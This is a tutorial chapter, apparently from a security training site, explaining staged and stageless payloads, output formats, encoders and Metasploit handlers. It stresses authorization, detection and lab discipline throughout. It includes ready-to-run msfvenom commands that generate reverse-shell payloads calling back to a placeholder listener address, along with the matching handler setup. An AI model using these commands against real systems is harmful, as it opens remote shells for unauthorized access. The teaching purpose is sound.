# Payload anatomy, staging and frameworks

A framework does not invent access. It packages code that runs after an execution primitive already exists. Understanding the artifact — stage, transport, handler, architecture — makes the difference between a lab exercise that works and one that fails for a trivial mismatch.

> This chapter explains concepts and command shapes only. No payload is generated or executed by this site. Use frameworks only on systems you own or have explicit written permission to test.

## The payload pipeline

```text
execution primitive -> payload -> transport -> handler -> session
```

| Stage | Question |
|---|---|
| Execution | How does code run on the target? |
| Payload | What code runs? |
| Transport | How does it reach the handler? |
| Handler | What protocol does the operator run? |
| Session | What can the operator do? |

A payload that is correct for one stage can fail at another. A Linux ELF payload will not run on Windows; a staged payload needs a second network path; a handler that expects a framework protocol will not work with a plain shell.

## Stageless versus staged

| Property | Stageless | Staged |
|---|---|---|
| Artifact | Full payload | Small stager + larger stage |
| Initial size | Larger | Smaller |
| Network stages | One | Two or more |
| Failure points | Fewer | More |
| Detection | One payload | Stager and stage |
| Use case | Simple, reliable lab | Size-constrained delivery |

A stager downloads or maps a larger stage. If the second connection is blocked, the first connection may appear to succeed but no session arrives.

## Shellcode and executable formats

A framework can emit:

| Format | Use |
|---|---|
| `elf` | Linux executable |
| `exe` | Windows executable |
| `dll` | Windows library |
| `macho` | macOS executable |
| `raw` | Raw shellcode |
| `c` | C array |
| `python` | Python snippet |
| `powershell` | PowerShell script |
| `war` / `jsp` | Java web artifacts |
| `aspx` | .NET web artifact |

The format must match the delivery mechanism. A raw shellcode blob cannot be double-clicked; it needs a loader.

## MSFVenom command shapes

MSFVenom combines a payload module with options and an output format:

```bash
msfvenom -p linux/x64/shell_reverse_tcp \
    LHOST=198.51.100.20 LPORT=4443 \
    -f elf -o lab-payload
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
    LHOST=198.51.100.20 LPORT=4443 \
    -f exe -o lab-payload.exe
```

```bash
msfvenom -p php/reverse_php \
    LHOST=198.51.100.20 LPORT=4443 \
    -f raw -o lab-payload.php
```

Read the flags:

| Flag | Meaning |
|---|---|
| `-p` | Payload module |
| `LHOST` | Listener address the payload will connect to |
| `LPORT` | Listener port |
| `-f` | Output format |
| `-o` | Output file |
| `-e` | Encoder (compatibility transform) |
| `-i` | Encoder iterations |
| `-b` | Bad-character avoidance |

A payload module name encodes platform, architecture and transport. `linux/x64/shell_reverse_tcp` is not interchangeable with `windows/x64/shell_reverse_tcp`.

## Handlers

A handler is the framework-side listener:

```text
msfconsole
use exploit/multi/handler
set payload linux/x64/shell_reverse_tcp
set LHOST 198.51.100.20
set LPORT 4443
run
```

The handler payload must match the generated payload. A mismatch can produce a connection with no usable session.

A plain shell handler is not the same as a framework agent handler. A Meterpreter or equivalent session uses a different protocol and command set.

## Encoders and “evasion”

Encoders transform bytes. They were originally useful for bad-character avoidance and size constraints. They are not a reliable antivirus or EDR bypass.

Modern detection uses:

- process ancestry and command lines;
- memory behavior and API calls;
- file reputation and signatures;
- network destinations and protocol metadata;
- correlation with the initial access vector.

A payload can be “encoded” and still be obvious. Do not treat encoding as an authorization or safety control.

## Session type is not privilege

A framework session runs as the user that started the payload. A Meterpreter session as `www-data` is still `www-data`. Privilege escalation is a separate vulnerability and a separate decision.

Similarly, a session type does not grant persistence. Persistence is a separate mechanism and a separate detection surface.

## What frameworks are good at

- consistent payload generation and handlers;
- session management and post-exploitation modules;
- a library of payload formats;
- repeatable lab exercises;
- documentation of options.

## What frameworks are not

- an authorization mechanism;
- a guarantee of evasion;
- a replacement for understanding the target;
- a safe default for production testing;
- a license to attack out-of-scope systems.

## Legal and ethical boundaries

Only use these techniques:

- on systems you own;
- on systems for which you have explicit written permission;
- within the agreed scope, time window and data handling rules;
- with a plan to stop, clean up and report.

A framework makes it easy to generate artifacts. That increases the need for scope discipline, not decreases it.

## Lab workflow

1. Define scope, authorization and stop conditions.
2. Build an isolated network with no production route.
3. Match payload architecture and transport to the target.
4. Start the handler and verify the listener.
5. Deliver through the intended execution primitive.
6. Record the payload hash, handler, timestamps and artifacts.
7. Capture detection evidence.
8. Stop the handler, remove artifacts and revoke credentials.
9. Report findings and detection gaps.

## Simulate it

- [Framework payloads — staging, handlers and behavior](#/sim/revshell-frameworks)
- [Detection and response](#/sim/revshell-detect-respond)

## References and further reading

- [Metasploit Unleashed — payloads and handlers](https://www.offsec.com/metasploit-unleashed/)
- [Metasploit documentation](https://docs.metasploit.com/)
- [MITRE ATT&CK — T1059 Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)
- [MITRE ATT&CK — T1027 Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [MITRE ATT&CK — T1071 Application Layer Protocol](https://attack.mitre.org/techniques/T1071/)
- [NIST SP 800-115 — Technical security testing](https://csrc.nist.gov/pubs/sp/800/115/final)
- [PTES — Penetration Testing Execution Standard](http://www.pentest-standard.org/)

Next: [Detection and defense: process, network and host evidence](#/learn/revshell-09-detection-defense).
